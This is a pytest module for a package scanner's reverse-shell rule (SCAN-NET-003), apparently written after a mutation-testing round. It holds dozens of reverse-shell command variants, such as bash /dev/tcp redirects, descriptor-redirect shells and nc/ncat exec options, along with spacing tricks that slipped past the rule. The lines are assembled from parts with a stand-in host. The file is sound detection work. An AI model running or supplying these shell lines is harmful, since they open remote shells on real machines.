"""Where SCAN-NET-003 needs a blank and where a word ends (fix round of step 15, three findings).

The independent verifier mutated the constant `REVERSE_SHELL` and three mutants survived every
test of the rule. Each is a boundary that no row pinned:

1. A blank is not needed where the grammar of a shell does not need one. `-i>&` is the option `-i`
   and a redirect, and `<&3>&3` is two redirects, so `bash -i>& /dev/tcp/H/P 0>&1` and
   `sh -i <&3>&3 2>&3` are reverse shells that the forms 0 and 1 did not read (a real scan of
   `scripts/run.sh` gave `SAFE`, with a medium `SCAN-NET-001` and no `SCAN-NET-003`). The forms 0,
   1 and 2 read a redirect that follows a shell, an option or a descriptor with or without a blank.
2. The long option of netcat that runs a program is the whole word `--exec` or `--sh-exec`
   (`--executable` and `--execute` are other words), a mutant without the lookahead read them.
3. An option of a shell is a dash and letters. A digit is no option of a shell (`-3` is an error,
   not a way to start one), so `bash -3 >& /dev/tcp/H/P` is not read, as before the fix.

No file of this test holds a whole attack line: each one is joined from parts at run time. The
rows that were red before the fix are the ones with no blank; the rows with a tab or with a word
that goes on pin what held before, so that a change to a character class turns them red too.
"""

from pathlib import Path
from typing import Final

import pytest

from tests.security.reverse_shell_helpers import RULE_ID, readers, scan_script
from tests.security.test_rules_reverse_shell import (
    BASH,
    HOST,
    MKFIFO,
    NC,
    NCAT,
    PORT,
    SH,
    SURFACES,
    TCP,
    UDP,
    filler,
    net_003,
    view_of,
)
from yakiire.security.models import Severity, Surface

type Row = tuple[int, str, str]  # the form that reads the line, the line, where the match starts

TAB: Final = "\t"
EXEC_FORM: Final = "exec 5<>" + TCP + HOST + "/" + PORT + "; "
LOOP_FORM: Final = "exec 4<>" + TCP + HOST + "/" + PORT + "; while read l <&4; do "
NETCAT_FORM: Final = 3
NETCAT_GAP: Final = 80  # the largest gap that form 3 allows between the command and its option

# a redirect that follows a shell, an option or a descriptor with no blank, or with a tab
NO_BLANK: Final[tuple[Row, ...]] = (
    # 0: the redirect follows the shell or its last option
    (0, f"{BASH} -i>& {TCP}{HOST}/{PORT} 0>&1", BASH),
    (0, f"{BASH} -i>&{TCP}{HOST}/{PORT} 0>&1", BASH),
    (0, f"{BASH}>& {TCP}{HOST}/{PORT} 0>&1", BASH),
    (0, f"{SH}>{TCP}{HOST}/{PORT} 0<&1 2>&1", SH),
    (0, f"{SH} -i&>{TCP}{HOST}/{PORT}", SH),
    (0, f"{BASH} -a -b -c>& {TCP}{HOST}/{PORT}", BASH),
    (0, f"{BASH} -li>& {TCP}{HOST}/{PORT}", BASH),
    (0, f"{BASH} -i{TAB}>& {TCP}{HOST}/{PORT} 0>&1", BASH),
    (0, f"{SH}{TAB}>&{TAB}{UDP}{HOST}/{PORT}", SH),
    # 0: a descriptor of up to three digits stands before the redirect (the next row is four)
    (0, f"{BASH} -i 196>& {TCP}{HOST}/{PORT}", BASH),
    # 1: the redirect of the input follows the shell or an option, the one of the output follows it
    (1, f"{SH} -i <&3>&3 2>&3", SH),
    (1, f"{SH} -i<&3 >&3", SH),
    (1, f"{SH}<&3>&3", SH),
    (1, f"{SH} -i<&3>&3 2>&3", SH),
    (1, f"{BASH} 0<&5>&5", BASH),
    (1, f"{BASH} -i -l<&10>&10", BASH),
    (1, f"{SH} -i <&3{TAB}>&3", SH),
    (1, f"{SH} -i{TAB}<&3 >&3", SH),
    # 2: a shell, or a loop that runs what it reads, on a descriptor of a socket device
    (2, f"{EXEC_FORM}{SH} -i<&5", "exec 5"),
    (2, f"{EXEC_FORM}{SH}<&5", "exec 5"),
    (2, f"{EXEC_FORM}{SH} -i{TAB}<&5", "exec 5"),
    (2, f"{LOOP_FORM}${{l}}>&4; done", "exec 4"),
    (2, f"{LOOP_FORM}$l>&4; done", "exec 4"),
    (2, f"{LOOP_FORM}$l{TAB}>&4; done", "exec 4"),
    # 3: the tab, and the long options of netcat that end at a blank, a tab or a `=`
    (NETCAT_FORM, f"{NC}{TAB}-e /bin/{SH} {HOST} {PORT}", NC),
    (NETCAT_FORM, f"{NC} -e{TAB}/bin/{SH} {HOST} {PORT}", NC),
    (NETCAT_FORM, f"{NCAT} {HOST} {PORT}{TAB}--exec ./payload", NCAT),
    (NETCAT_FORM, f"{NCAT} --exec{TAB}./payload {HOST} {PORT}", NCAT),
    (NETCAT_FORM, f"{NCAT} --sh-exec{TAB}./payload {HOST} {PORT}", NCAT),
    (NETCAT_FORM, f"{NCAT} --sh-exec=./payload {HOST} {PORT}", NCAT),
)

# lines that a looser regex would read: another word, another descriptor, a digit for an option
NOT_READ: Final[tuple[str, ...]] = (
    # a long option of netcat that only starts with the one that runs a program
    f"{NCAT} --executable {HOST} {PORT}",
    f"{NCAT} --execute {HOST} {PORT}",
    f"{NCAT} --sh-executable {HOST} {PORT}",
    f"{NCAT} --exec-x {HOST} {PORT}",
    f"{NCAT} --execution {HOST} {PORT}",
    # a digit is no option of a shell
    f"{BASH} -3 >& {TCP}{HOST}/{PORT} 0>&1",
    f"{BASH} -i -3 >& {TCP}{HOST}/{PORT} 0>&1",
    f"{SH} -i3 >& {TCP}{HOST}/{PORT}",
    f"{BASH} -3>& {TCP}{HOST}/{PORT}",
    f"{SH} -9 <&3 >&3",
    f"{EXEC_FORM}{SH} -3<&5",
    # an option starts after a blank: `-i-l` is one word, which is no option of a shell
    f"{BASH} -i-l >& {TCP}{HOST}/{PORT} 0>&1",
    f"{SH} -i-l <&3 >&3",
    # a descriptor before the redirect has up to three digits, and a loop is the word `do`
    f"{BASH} -i 1966>& {TCP}{HOST}/{PORT}",
    f"{EXEC_FORM}undo $l>&5",
    f"{LOOP_FORM}redo $l >&4; done",
    # a named pipe between a shell and openssl is a connection only when openssl is a client
    f"{MKFIFO} /tmp/s; {SH} -i < /tmp/s 2>&1 | openssl x509 > /tmp/s",
    f"{MKFIFO} /tmp/s; openssl x509 < /tmp/s | {SH} > /tmp/s",
    # no blank still needs a shell that is a word, and a socket device or the same descriptor
    f"{BASH}>& log.txt",
    f"{BASH} -i>& log.txt",
    f"./run.{SH}>& {TCP}{HOST}/{PORT}",
    f"{BASH}2>& {TCP}{HOST}/{PORT}",
    f"{BASH}-i>& {TCP}{HOST}/{PORT}",
    f"{BASH}ful>& {TCP}{HOST}/{PORT}",
    f"{SH}x<&3>&3",
    f"{EXEC_FORM}{SH}x<&5",
    f"{SH} <&3>&4",
    f"{SH}<&3>&4",
    f"{SH} <&0>&0",
    f"{SH} <&1>&1",
    f"{SH} <&0>&1",
    f"{SH} <&3>&33",
    f"{SH} <&33>&3",
    f"{SH} <&31>&3",
    f"{SH} <&3>&3x",
)

# the lines of the verifier, scanned as the script `scripts/run.sh`: each was `SAFE` before the fix
SCANNED_AS_REVERSE_SHELLS: Final[tuple[str, ...]] = (
    f"{BASH} -i>& {TCP}{HOST}/{PORT} 0>&1",
    f"{BASH} -i>&{TCP}{HOST}/{PORT} 0>&1",
    f"{SH} -i <&3>&3 2>&3",
)


def _severity(surface: Surface) -> Severity:
    return Severity.CRITICAL if surface == "code" else Severity.MEDIUM


@pytest.mark.parametrize(("form", "line", "start"), NO_BLANK, ids=[row[1][:60] for row in NO_BLANK])
def test_a_redirect_with_no_blank_before_it_is_read_by_its_form_and_no_other(
    form: int, line: str, start: str
) -> None:
    assert readers(line) == [form]


@pytest.mark.parametrize("surface", SURFACES)
@pytest.mark.parametrize(("form", "line", "start"), NO_BLANK, ids=[row[1][:60] for row in NO_BLANK])
def test_a_redirect_with_no_blank_before_it_is_one_finding_at_the_first_word(
    form: int, line: str, start: str, surface: Surface
) -> None:
    (found,) = net_003(view_of(line, surface))
    assert (found.rule_id, found.severity) == (RULE_ID, _severity(surface))
    assert (found.line, found.col) == (1, line.index(start) + 1)


@pytest.mark.parametrize("line", NOT_READ, ids=[text[:60] for text in NOT_READ])
def test_another_word_a_digit_for_an_option_or_another_descriptor_is_no_hit(line: str) -> None:
    assert readers(line) == []


@pytest.mark.parametrize("surface", SURFACES)
@pytest.mark.parametrize("line", NOT_READ, ids=[text[:60] for text in NOT_READ])
def test_no_surface_reads_a_line_that_the_boundaries_leave_alone(
    line: str, surface: Surface
) -> None:
    assert net_003(view_of(line, surface)) == ()


@pytest.mark.parametrize("package", ["traditional", "openbsd"])
def test_the_suffix_of_a_netcat_package_is_not_counted_in_the_gap_of_the_command(
    package: str,
) -> None:
    """`nc.openbsd` is the name of the command; the gap of 80 characters starts after it."""
    before, after = f"{NC}.{package}", f" -e /bin/{SH}"
    assert readers(before + filler(NETCAT_GAP) + after) == [NETCAT_FORM]
    assert readers(before + filler(NETCAT_GAP + 1) + after) == []


@pytest.mark.parametrize("line", SCANNED_AS_REVERSE_SHELLS)
def test_a_script_with_a_shell_and_no_blank_before_the_redirect_is_do_not_install(
    tmp_path: Path, line: str
) -> None:
    exit_code, recommendation, rule_ids = scan_script(tmp_path, line)
    assert (exit_code, recommendation) == (1, "DO_NOT_INSTALL")
    assert RULE_ID in rule_ids


def test_a_script_that_gives_a_shell_a_digit_for_an_option_is_not_a_reverse_shell(
    tmp_path: Path,
) -> None:
    exit_code, recommendation, rule_ids = scan_script(
        tmp_path, f"{BASH} -3 >& {TCP}{HOST}/{PORT} 0>&1"
    )
    assert (exit_code, recommendation) == (0, "SAFE")
    assert RULE_ID not in rule_ids
